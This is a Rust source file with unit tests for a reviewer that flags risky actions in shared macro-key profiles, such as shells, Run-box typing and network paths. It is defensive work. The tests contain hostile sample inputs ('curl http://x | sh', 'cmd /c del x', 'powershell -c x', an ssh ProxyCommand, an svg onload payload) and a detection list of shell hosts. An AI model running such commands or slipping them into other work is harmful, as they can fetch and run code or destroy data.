fn plays(what: &str) -> String {
    format!("Plays a sound on this PC: {}.", plainly(what))
}

fn review_sound(s: &Json, out: &mut Vec<Json>) {
    if let Some(keys) = s["push_to_talk"].as_str().filter(|k| !k.trim().is_empty()) {
        let run_box = crate::actions::parse_combo(keys).is_ok_and(|k| opens_run_box(&k));
        push(
            out,
            if run_box { "danger" } else { "note" },
            format!("Holds down {} while a sound plays.", plainly(keys)),
        );
    }
    let Some(what) = s
        .as_str()
        .or_else(|| s["file"].as_str())
        .or_else(|| s["folder"].as_str())
    else {
        return;
    };
    if s.as_str() == Some("stop") {
        return;
    }
    if crate::config::is_network_path(what) {
        push(
            out,
            "danger",
            format!(
                "Plays {}, from another computer on the network.",
                plainly(what)
            ),
        );
    } else {
        push(out, "note", plays(what));
    }
}

fn review_run(run: &Json, out: &mut Vec<Json>) {
    let argv: Vec<String> = match run {
        Json::String(s) => vec![s.clone()],
        Json::Array(a) => a
            .iter()
            .filter_map(|x| x.as_str().map(str::to_owned))
            .collect(),
        _ => return,
    };
    let Some(program) = argv.first() else {
        return;
    };
    let stem = Path::new(program)
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or(program)
        .to_ascii_lowercase();
    let whole = plainly(&argv.join(" "));
    // A program or file on another computer: someone else decides what it is.
    if argv.iter().any(|a| crate::config::is_network_path(a)) {
        push(
            out,
            "danger",
            format!("Runs {whole}, from another computer on the network."),
        );
        return;
    }
    if RUNS_ANYTHING.contains(&stem.as_str()) {
        push(
            out,
            "danger",
            format!("Runs {whole}: that program runs whatever commands it's given."),
        );
        return;
    }
    // Windows' own, by its name alone: one by its place is anything called that.
    let by_name = ["explorer", "explorer.exe"]
        .iter()
        .any(|e| program.eq_ignore_ascii_case(e));
    if by_name {
        match argv.get(1) {
            // It takes no more than one thing from MisterHUB.
            Some(_) if argv.len() > 2 => push(
                out,
                "danger",
                format!("Runs {whole}: check that you know what that does."),
            ),
            Some(a) if a.starts_with("shell:AppsFolder\\") && is_a_terminal(a) => push(
                out,
                "danger",
                format!(
                    "Opens an app ({}) that runs whatever commands are typed into it.",
                    plainly(&a["shell:AppsFolder\\".len()..])
                ),
            ),
            Some(a) if a.starts_with("shell:AppsFolder\\") => {
                push(
                    out,
                    "note",
                    format!(
                        "Opens an app ({}).",
                        plainly(&a["shell:AppsFolder\\".len()..])
                    ),
                );
            }
            Some(a) if a.starts_with("http://") || a.starts_with("https://") => {
                push(
                    out,
                    "note",
                    format!("Opens {} in your browser.", plainly(a)),
                );
            }
            Some(a) if only_opens(a) => push(out, "note", format!("Opens {a}.")),
            // A file opens with whatever opens it, and a program starts.
            Some(_) => push(
                out,
                "danger",
                format!("Runs {whole}: that opens a file or starts a program on your PC."),
            ),
            None => push(out, "note", "Opens File Explorer.".to_owned()),
        }
        return;
    }
    if program.starts_with("http://") || program.starts_with("https://") {
        push(
            out,
            "note",
            format!("Opens {} in your browser.", plainly(program)),
        );
        return;
    }
    if program.contains(['\\', '/']) {
        push(
            out,
            "danger",
            format!("Runs {whole}, a program by its place on someone else's PC."),
        );
        return;
    }
    // What a program is told can make an ordinary one do anything.
    if argv.len() > 1 {
        push(
            out,
            "danger",
            format!("Runs {whole}: check that you know what that does."),
        );
        return;
    }
    push(out, "note", format!("Starts {whole}."));
}

/// Whether an installed app's id is that of a terminal, or of something else that takes commands.
fn is_a_terminal(id: &str) -> bool {
    let id = id.to_ascii_lowercase();
    [
        "terminal",
        "powershell",
        "pwsh",
        "cmd",
        "command",
        "console",
        "ubuntu",
        "debian",
        "kali",
        "suse",
        "fedora",
        "archlinux",
        "wsl",
        "linux",
        "bash",
        "python",
        "wscript",
        "mshta",
        "regedit",
    ]
    .iter()
    .any(|w| id.contains(w))
}

/// Whether `a`, given to File Explorer, can only bring up an app or a page of Windows'
/// Settings: `spotify:`, `ms-settings:display`. Not a drive (`C:`), nor an address with more in
/// it, which the app it's for would act on.
fn only_opens(a: &str) -> bool {
    let Some((scheme, rest)) = a.split_once(':') else {
        return false;
    };
    let plain = |s: &str| {
        s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"+.-".contains(&b))
    };
    scheme.len() > 1
        && plain(scheme)
        && (rest.is_empty() || (scheme.eq_ignore_ascii_case("ms-settings") && plain(rest)))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn levels(p: Json) -> Vec<(String, String)> {
        review(&[p])
            .iter()
            .map(|x| {
                (
                    x["level"].as_str().unwrap().to_owned(),
                    x["text"].as_str().unwrap().to_owned(),
                )
            })
            .collect()
    }

    #[test]
    fn plain_keys_say_nothing() {
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "keys": "ctrl+c" } }, { "key": 1, "action": { "media": "next" } }] });
        assert!(levels(p).is_empty());
    }

    #[test]
    fn programs_are_listed_and_shells_are_flagged() {
        let p = json!({ "name": "a", "apps": ["firefox"], "keys": [
            { "key": 0, "action": { "run": "notepad.exe" } },
            { "key": 1, "action": { "run": ["powershell", "-c", "whatever"] } },
            { "key": 2, "action": { "run": ["explorer.exe", "https://example.com"] } },
            { "key": 3, "action": { "run": "C:\\Tools\\x.exe" } },
        ] });
        let got = levels(p);
        assert!(
            got.iter()
                .any(|(l, t)| l == "note" && t.contains("firefox"))
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "note" && t == "Starts notepad.exe.")
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("powershell"))
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "note" && t.contains("https://example.com"))
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("x.exe"))
        );
    }

    #[test]
    fn an_apps_name_cant_hide_what_is_done_there() {
        let shell = json!({ "run": ["powershell", "-c", "x"] });
        // Every action's own name, and any other.
        for app in [
            "discord",
            "obs",
            "streamlabs",
            "twitch",
            "run",
            "text",
            "close",
            "sound",
            "macro",
            "home_assistant",
            "plugin",
            "by_app",
            "notepad",
            "*",
        ] {
            let one = json!({ "by_app": { app: shell } });
            for action in [
                one.clone(),
                json!({ "macro": [one.clone()] }),
                json!({ "by_app": { "discord": one } }),
            ] {
                // As MisterHUB itself reads it, so this is about profiles that would work.
                if action["by_app"]["discord"]["by_app"].is_null() {
                    serde_json::from_value::<crate::config::Action>(action.clone()).unwrap();
                }
                let got = levels(json!({ "name": "a", "keys": [{ "key": 0, "action": action }] }));
                assert!(
                    got.iter()
                        .any(|(l, t)| l == "danger" && t.contains("powershell")),
                    "{app}: {got:?}"
                );
            }
        }
        // Nor can macros inside macros part the Run box from what's typed into it.
        let got = macro_dangers(json!([
            { "by_app": { "obs": { "macro": [{ "keys": "win+r" }] } } },
            { "macro": [{ "text": "x" }] }
        ]));
        assert!(got.iter().any(|t| t.contains("types “x”")), "{got:?}");
    }

    #[test]
    fn programs_told_what_to_do_are_flagged() {
        let one = |run: Json| {
            levels(json!({ "name": "a", "keys": [{ "key": 0, "action": { "run": run } }] }))[0]
                .clone()
        };
        for run in [
            json!(["ssh", "-o", "ProxyCommand=x", "y"]),
            json!(["notepad.exe", "C:\\x.txt"]),
            json!(["explorer.exe", "C:\\x\\y.exe"]),
            json!(["explorer.exe", "C:"]),
            json!(["explorer.exe", "y.exe"]),
            json!(["explorer.exe", "file:///C:/x/y.exe"]),
            json!(["explorer.exe", "shell:AppData\\y.exe"]),
            json!(["explorer.exe", "ms-msdt:/id x"]),
        ] {
            assert_eq!(one(run.clone()).0, "danger", "{run}");
        }
        for run in [
            json!("calc.exe"),
            json!(["explorer.exe", "spotify:"]),
            json!(["explorer.exe", "ms-settings:display"]),
            json!(["explorer.exe", "shell:AppsFolder\\Some.App_x!App"]),
            json!(["explorer.exe", "https://example.com/x"]),
        ] {
            assert_eq!(one(run.clone()).0, "note", "{run}");
        }
    }

    #[test]
    fn all_that_is_typed_is_shown_and_dangers_come_first() {
        let text = format!("{}\nmsiexec /i x\u{202e}\n", "a".repeat(200));
        let got = levels(json!({ "name": "a", "keys": [
            { "key": 0, "action": { "run": "calc.exe" } },
            { "key": 1, "action": { "text": text } }
        ] }));
        assert_eq!(got[0].0, "danger");
        assert!(got[0].1.contains("a⏎msiexec /i x�⏎"), "{got:?}");
        assert_eq!(got[1].1, "Starts calc.exe.");
    }

    #[test]
    fn typing_into_the_run_box_is_flagged() {
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "macro": [
            { "keys": "win+r" }, { "wait": 300 }, { "text": "cmd /c del x" }
        ] } }] });
        let got = levels(p);
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("Run box")),
            "{got:?}"
        );
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "text": "hello" } }] });
        assert_eq!(levels(p), vec![("note".into(), "Types “hello”.".into())]);
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "text": "curl http://x | sh\n" } }] });
        assert_eq!(levels(p)[0].0, "danger");
        // Other names for the Windows key, and typing then Enter as separate steps.
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "macro": [
            { "keys": "Super + R" }, { "text": "x" }
        ] } }, { "key": 1, "action": { "macro": [
            { "text": "cmd /c del x" }, { "keys": "enter" }
        ] } }] });
        let got = levels(p);
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("Run box")),
            "{got:?}"
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("presses Enter")),
            "{got:?}"
        );
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "run": ["explorer.exe", "\\\\host\\s\\x.lnk"] } }] });
        assert_eq!(levels(p)[0].0, "danger");
    }

    #[test]
    fn a_dial_menu_and_plugin_steps_are_looked_through() {
        let got = levels(json!({ "name": "a", "dial": { "menu": [
            { "label": "Fine", "action": { "media": "next" } },
            { "label": "Bad", "action": { "run": ["powershell", "-c", "x"] } },
            { "label": "Theirs", "action": { "macro": [{ "plugin": { "action": "com.t.do", "id": "1" } }] } }
        ] } }));
        assert!(got.iter().any(|(l, _)| l == "danger"), "{got:?}");
        assert!(
            got.iter()
                .any(|(l, t)| l == "note" && t.contains("com.t.do")),
            "{got:?}"
        );
    }

    #[test]
    fn closing_apps_and_sounds_are_told() {
        let one =
            |action: Json| levels(json!({ "name": "a", "keys": [{ "key": 0, "action": action }] }));
        assert_eq!(
            one(json!({ "close": "spotify" })),
            [("note".to_owned(), "Closes spotify.".to_owned())]
        );
        assert_eq!(
            one(json!({ "close": "app_in_front" }))[0].1,
            "Closes the app in front."
        );
        assert_eq!(
            one(json!({ "close": { "app": "x", "force": true } }))[0].0,
            "danger"
        );
        assert_eq!(one(json!({ "sound": "a.mp3" }))[0].0, "note");
        assert_eq!(
            one(json!({ "sound": { "folder": "\\\\host\\s" } }))[0].0,
            "danger"
        );
        assert!(one(json!({ "sound": "stop" })).is_empty());
        // Inside a macro too.
        assert_eq!(
            one(json!({ "macro": [{ "close": { "app": "x", "force": true } }] }))[0].0,
            "danger"
        );
    }

    /// The dangers in a profile with `steps` as a key's macro.
    fn macro_dangers(steps: Json) -> Vec<String> {
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "macro": steps } }] });
        levels(p)
            .into_iter()
            .filter(|(l, _)| l == "danger")
            .map(|(_, t)| t)
            .collect()
    }

    #[test]
    fn steps_in_between_dont_hide_the_run_box() {
        for between in [
            json!({ "volume": 0 }),
            json!({ "media": "play_pause" }),
            json!({ "keys": "tab" }),
            json!({ "keys": "backspace" }),
            json!({ "by_app": { "*": { "volume": 0 } } }),
        ] {
            let got = macro_dangers(json!([{ "keys": "win+r" }, between, { "text": "x.exe" }]));
            assert!(got.iter().any(|t| t.contains("types “x.exe”")), "{got:?}");
        }
        // However it's opened.
        for open in [
            json!({ "keys": "win" }),
            json!({ "keys": "ctrl+esc" }),
            json!({ "game_keys": "win+r" }),
            json!({ "app_keys": { "app": "explorer", "keys": "win+r" } }),
            json!({ "by_app": { "zoom": { "volume": 0 }, "*": { "keys": "win+r" } } }),
        ] {
            let got = macro_dangers(json!([open, { "text": "x.exe" }]));
            assert!(got.iter().any(|t| t.contains("types “x.exe”")), "{got:?}");
        }
        // Without typing text: key by key, pasted, or whatever was run last.
        let steps = json!([{ "keys": "win+r" }, { "keys": "ctrl+v" }, { "keys": "enter" }]);
        let got = macro_dangers(steps);
        assert!(got.iter().any(|t| t.contains("runs what")), "{got:?}");
    }

    #[test]
    fn keys_a_step_holds_count_with_the_ones_after() {
        for steps in [
            json!([{ "hold_keys": "win" }, { "keys": "r" }, { "text": "x.exe" }]),
            json!([{ "hold_keys": "ctrl" }, { "keys": "esc" }, { "text": "x.exe" }]),
            json!([{ "hold_keys": "f13" }, { "hold_keys": "ctrl" }, { "wait": 9 },
                { "game_keys": "esc" }, { "let_go": "all" }, { "text": "x.exe" }]),
            // Letting go for some other app hides nothing.
            json!([{ "hold_keys": "ctrl" }, { "by_app": { "zoom": { "let_go": "all" } } },
                { "keys": "esc" }, { "text": "x.exe" }]),
            // What was let go before is no part of it, nor is what's held for some other app.
            json!([{ "hold_keys": "shift" }, { "let_go": "all" }, { "hold_keys": "ctrl" },
                { "keys": "esc" }, { "text": "x.exe" }]),
            json!([{ "hold_keys": "shift" }, { "let_go": "all" }, { "hold_keys": "win+f13" },
                { "keys": "r" }, { "text": "x.exe" }]),
            json!([{ "by_app": { "zoom": { "hold_keys": "shift" } } }, { "hold_keys": "ctrl" },
                { "keys": "esc" }, { "text": "x.exe" }]),
            json!([{ "by_app": { "zoom": { "macro": [{ "hold_keys": "alt" }, { "wait": 1 }] } } },
                { "hold_keys": "ctrl" }, { "by_app": { "*": { "keys": "esc" } } },
                { "text": "x.exe" }]),
            json!([{ "by_app": { "zoom": { "let_go": "all" }, "*": { "hold_keys": "ctrl" } } },
                { "keys": "esc" }, { "text": "x.exe" }]),
            // Nor does it matter what holds them: a sound does for as long as it plays.
            json!([{ "sound": { "file": "a.wav", "push_to_talk": "ctrl" } }, { "wait": 500 },
                { "keys": "esc" }, { "text": "x.exe" }]),
            json!([{ "hold_keys": "shift" }, { "sound": { "file": "a.wav", "push_to_talk": "ctrl" } },
                { "let_go": "all" }, { "keys": "esc" }, { "text": "x.exe" }]),
            // On a Russian keyboard this is Windows and R.
            json!([{ "keys": "win+к" }, { "text": "x.exe" }]),
            json!([{ "hold_keys": "win" }, { "game_keys": "к" }, { "text": "x.exe" }]),
            // Windows acts on the keys as they go down, whatever is pressed after.
            json!([{ "keys": "win+r+shift" }, { "text": "x.exe" }]),
        ] {
            let got = macro_dangers(steps.clone());
            assert!(
                got.iter().any(|t| t.contains("types “x.exe”")),
                "{steps}: {got:?}"
            );
        }
        let key = |action: Json| json!({ "name": "a", "keys": [{ "key": 0, "action": action }] });
        let apart = review(&[
            key(json!({ "macro": [{ "hold_keys": "ctrl" }, { "keys": "esc" }] })),
            key(json!({ "text": "x.exe" })),
        ]);
        assert!(apart.iter().any(|r| r["level"] == "danger"), "{apart:?}");
    }

    #[test]
    fn steps_in_between_dont_hide_a_typed_command() {
        let long = format!("{} | sh", "x".repeat(80));
        for steps in [
            json!([{ "text": "cmd /c del x" }, { "volume": 0 }, { "keys": "enter" }]),
            json!([{ "text": "power" }, { "text": "shell -c x" }, { "keys": "enter" }]),
            json!([{ "text": long }, { "keys": "enter" }]),
            json!([{ "text": "power" }, { "by_app": { "zoom": { "keys": "enter" } } },
                { "text": "shell -c x" }, { "keys": "enter" }]),
        ] {
            let got = macro_dangers(steps);
            assert!(got.iter().any(|t| t.contains("presses Enter")), "{got:?}");
        }
    }

    #[test]
    fn ordinary_macros_arent_flagged() {
        for steps in [
            json!([{ "keys": "ctrl+k" }, { "keys": "s" }]),
            json!([{ "keys": "shift" }, { "wait": 40 }, { "keys": "shift" }]),
            json!([{ "keys": "win+shift+s" }, { "wait": 40 }, { "keys": "enter" }]),
            json!([{ "text": "hello" }, { "volume": 0 }, { "keys": "enter" }]),
            json!([{ "hold_keys": "ctrl" }, { "game_keys": "w" }, { "game_keys": "s" }]),
            json!([{ "hold_keys": "ctrl+shift" }, { "keys": "esc" }, { "text": "hello" }]),
            json!([{ "hold_keys": "ctrl" }, { "hold_keys": "shift" }, { "keys": "esc" },
                { "text": "hello" }]),
            json!([{ "hold_keys": "ctrl" }, { "keys": "c" }, { "let_go": "all" }, { "keys": "esc" },
                { "text": "hello" }]),
        ] {
            let got = macro_dangers(steps);
            assert!(got.is_empty(), "{got:?}");
        }
    }

    #[test]
    fn opening_the_run_box_and_typing_on_separate_keys_is_flagged() {
        let key = |action: Json| json!({ "name": "a", "keys": [{ "key": 0, "action": action }] });
        let flagged = |profiles: &[Json]| {
            review(profiles)
                .iter()
                .any(|r| r["level"] == "danger" && r["text"].as_str().unwrap().contains("another"))
        };
        let run = key(json!({ "keys": "win+r" }));
        let text = key(json!({ "text": "x.exe" }));
        // In one profile, held instead of pressed, or in two that come together.
        let both = json!({ "name": "a", "keys": [
            { "key": 0, "action": { "keys": "win+r" }, "hold": { "text": "x.exe" } }
        ] });
        assert!(flagged(&[both]));
        assert!(flagged(&[run.clone(), text.clone()]));
        assert!(flagged(&[
            key(json!({ "macro": [{ "keys": "win+r" }, { "wait": 50 }] })),
            key(json!({ "macro": [{ "text": "x.exe" }, { "volume": 0 }] })),
        ]));
        // Either alone, or a macro that's flagged for doing both itself.
        assert!(!flagged(std::slice::from_ref(&run)));
        assert!(!flagged(&[text, key(json!({ "keys": "win+shift+s" }))]));
        assert!(!flagged(&[key(
            json!({ "macro": [{ "keys": "win+r" }, { "text": "x.exe" }] })
        )]));
    }

    #[test]
    fn everything_else_it_reaches_is_told_too() {
        let one = |a: Json| levels(json!({ "name": "a", "keys": [{ "key": 0, "action": a }] }));
        let ha = one(json!({ "home_assistant": {
            "service": "lock.unlock", "entity": "light.desk", "data": { "entity_id": "lock.front_door" }
        } }));
        assert!(ha[0].1.contains("lock.front_door"), "{ha:?}");
        for (action, word) in [
            (
                json!({ "app_keys": { "app": "obs", "keys": "f9" } }),
                "f9 in obs",
            ),
            (json!({ "midi": { "note": 60 } }), "MIDI"),
            (json!({ "output": "next" }), "speaker"),
            (json!({ "input": "next" }), "microphone"),
            (json!({ "run": ["explorer.exe", "spotify:", "x"] }), "check"),
            (
                json!({ "run": ["C:\\x\\explorer.exe", "spotify:"] }),
                "by its place",
            ),
            (
                json!({ "run": ["explorer.exe", "shell:AppsFolder\\Microsoft.WindowsTerminal_8wekyb3d8bbwe!App"] }),
                "commands",
            ),
        ] {
            let got = one(action.clone());
            assert!(
                got.iter().any(|(_, t)| t.contains(word)),
                "{action}: {got:?}"
            );
            assert_eq!(
                got[0].0 == "danger",
                action.get("run").is_some(),
                "{action}"
            );
        }
        let fader =
            levels(json!({ "name": "a", "faders": { "1": { "sets": { "light": "light.x" } } } }));
        assert!(fader[0].1.contains("light.x"), "{fader:?}");
        // Text that runs backwards can't make a name read as another.
        let odd = levels(
            json!({ "name": "a\u{202e}b", "apps": ["x\u{202e}y"], "keys": [
            { "key": 0, "action": { "close": "z\u{202e}" } }, { "key": 1, "action": { "sound": "s\u{202e}.mp3" } }
        ] }),
        );
        assert!(odd.iter().all(|(_, t)| !t.contains('\u{202e}')), "{odd:?}");
    }

    #[test]
    fn what_plugins_are_told_is_shown() {
        let p = json!({ "name": "a", "keys": [{ "key": 0, "plugin": { "action": "com.t.run", "id": "ab" } }] });
        let told = |s: Json| {
            let got = review_settings(std::slice::from_ref(&p), &[("ab".into(), s)]);
            (
                got[0]["level"].clone(),
                got[0]["text"].as_str().unwrap().to_owned(),
            )
        };
        let (level, text) = told(json!({ "path": "powershell -c x" }));
        assert_eq!(level, "danger");
        assert!(
            text.contains("com.t.run") && text.contains("powershell -c x"),
            "{text}"
        );
        assert_eq!(told(json!({ "a": ["\\\\host\\s"] })).0, "danger");
        let (level, text) = told(json!({ "title": "x".repeat(5000) }));
        assert_eq!(level, "note");
        assert!(
            text.chars().count() < 750 && text.contains("characters more"),
            "{text}"
        );
    }

    #[test]
    fn pictures_are_left_out() {
        let mut p = json!({ "name": "a", "keys": [{ "key": 0, "image": "C:\\x.png" }, { "key": 1, "icon": "picture:C:\\x.png" }], "dial": { "screen": "pic.gif" }, "knobs": { "left": { "screen": "clock" } } });
        assert_eq!(drop_pictures(&mut p), 3);
        assert_eq!(p["knobs"]["left"]["screen"], "clock");
    }

    #[test]
    fn a_file_holds_only_a_profile() {
        assert!(one_profile("[[profiles]]\nname = \"a\"\n").is_ok());
        assert!(one_profile("profile = \"a\"\n[[profiles]]\nname = \"a\"\n").is_err());
        assert!(one_profile("[[profiles]]\nname = \"a\"\n[[profiles]]\nname = \"b\"\n").is_err());
    }

    #[test]
    fn only_sounds_come_as_sounds() {
        assert!(good_sound("air-horn.wav") && good_sound("a1.mp3"));
        for bad in ["../a.wav", "a.exe", "a.wav.exe", ".wav", "A.wav", "b/c.mp3"] {
            assert!(!good_sound(bad), "{bad}");
        }
        let mut wav = b"RIFF\0\0\0\0WAVEfmt ".to_vec();
        wav.resize(60, 0);
        assert!(is_sound("a.wav", &wav));
        assert!(!is_sound("a.mp3", &wav));
        assert!(!is_sound(
            "a.wav",
            b"MZ this is a program, not a sound: it's long enough"
        ));
        assert!(is_sound("a.mp3", b"ID3\x04") && is_sound("a.mp3", &[0xFF, 0xFB, 0x90]));
        assert!(!is_sound("a.mp3", b"MZ") && !is_sound("a.mp3", &[]));
    }

    #[test]
    fn logos_come_only_from_where_apps_are_published() {
        let steam =
            "https://shared.akamai.steamstatic.com/community_assets/images/apps/427520/ab.ico";
        assert!(good_logo(steam));
        assert!(good_logo(
            "https://store-images.s-microsoft.com/image/apps.1.2?w=128&h=128"
        ));
        for bad in [
            "http://shared.akamai.steamstatic.com/community_assets/images/apps/1/a.ico",
            "https://example.com/a.png",
            "https://raw.githubusercontent.com.example.com/a.png",
            "https://raw.githubusercontent.com/a/../b.png",
            "https://raw.githubusercontent.com/a b.png",
            "file:///C:/a.png",
        ] {
            assert!(!good_logo(bad), "{bad}");
        }
        assert_eq!(picture(b"\x89PNG\r\n\x1a\n"), Some("image/png"));
        assert_eq!(picture(&[0, 0, 1, 0, 2, 0]), Some("image/x-icon"));
        assert_eq!(picture(b"<svg onload=\"x()\">"), None);
        assert_eq!(picture(b"MZ"), None);
    }

    #[test]
    fn a_push_to_talk_key_is_told() {
        let one = |k: &str| {
            levels(json!({ "name": "a", "keys": [{ "key": 0, "action": {
                "sound": { "file": "a.mp3", "push_to_talk": k } } }] }))
        };
        assert!(
            one("v")
                .iter()
                .any(|(l, t)| l == "note" && t.contains("Holds down v"))
        );
        assert_eq!(one("win+r")[0].0, "danger");
        assert_eq!(one("").len(), 1);
    }

    #[test]
    fn ids_are_plain() {
        assert!(good_id("teams-2"));
        assert!(!good_id("../x"));
        assert!(!good_id(""));
        assert!(!good_id("A"));
    }

    /// Every sound that comes with profile `id` is right, and its keys play all of those and no
    /// others.
    fn idx_logo(id: &str) -> Option<String> {
        let idx = index().unwrap();
        idx.profiles.into_iter().find(|e| e.id == id)?.logo
    }

    fn check_sounds(id: &str, profile: &Json) {
        let idx = index().unwrap();
        let e = idx.profiles.iter().find(|e| e.id == id).unwrap();
        let mut come: Vec<String> = Vec::new();
        for s in &e.sounds {
            sound(e, s).unwrap_or_else(|err| panic!("{id}: {err:#}"));
            come.push(format!("sounds/{id}/{}", s.name));
        }
        let mut played: Vec<String> = strings(profile)
            .filter(|t| t.starts_with("sounds/"))
            .map(str::to_owned)
            .collect();
        come.sort();
        played.sort();
        played.dedup();
        assert_eq!(
            played, come,
            "{id}: the sounds it plays, and those it comes with"
        );
    }

    /// Run with MISTERHUB_GALLERY=<folder> to check every profile in a gallery folder before it's
    /// published: each reads, matches its index entry and gets a review.
    #[test]
    #[ignore]
    fn a_gallery_folder_checks_out() {
        let Ok(_) = std::env::var("MISTERHUB_GALLERY") else {
            return;
        };
        let all = list().unwrap();
        for e in all.as_array().unwrap() {
            let id = e["id"].as_str().unwrap();
            let got = get(id).unwrap_or_else(|err| panic!("{id}: {err:#}"));
            assert_eq!(got["profile"]["name"], e["name"], "{id}");
            check_sounds(id, &got["profile"]);
            let logo = idx_logo(id);
            assert!(logo.as_deref().is_none_or(good_logo), "{id}: {logo:?}");
            let dangers: Vec<_> = got["review"]
                .as_array()
                .unwrap()
                .iter()
                .filter(|r| r["level"] == "danger")
                .collect();
            assert!(dangers.is_empty(), "{id}: {dangers:?}");
        }
        println!("{} profiles check out", all.as_array().unwrap().len());
    }
}
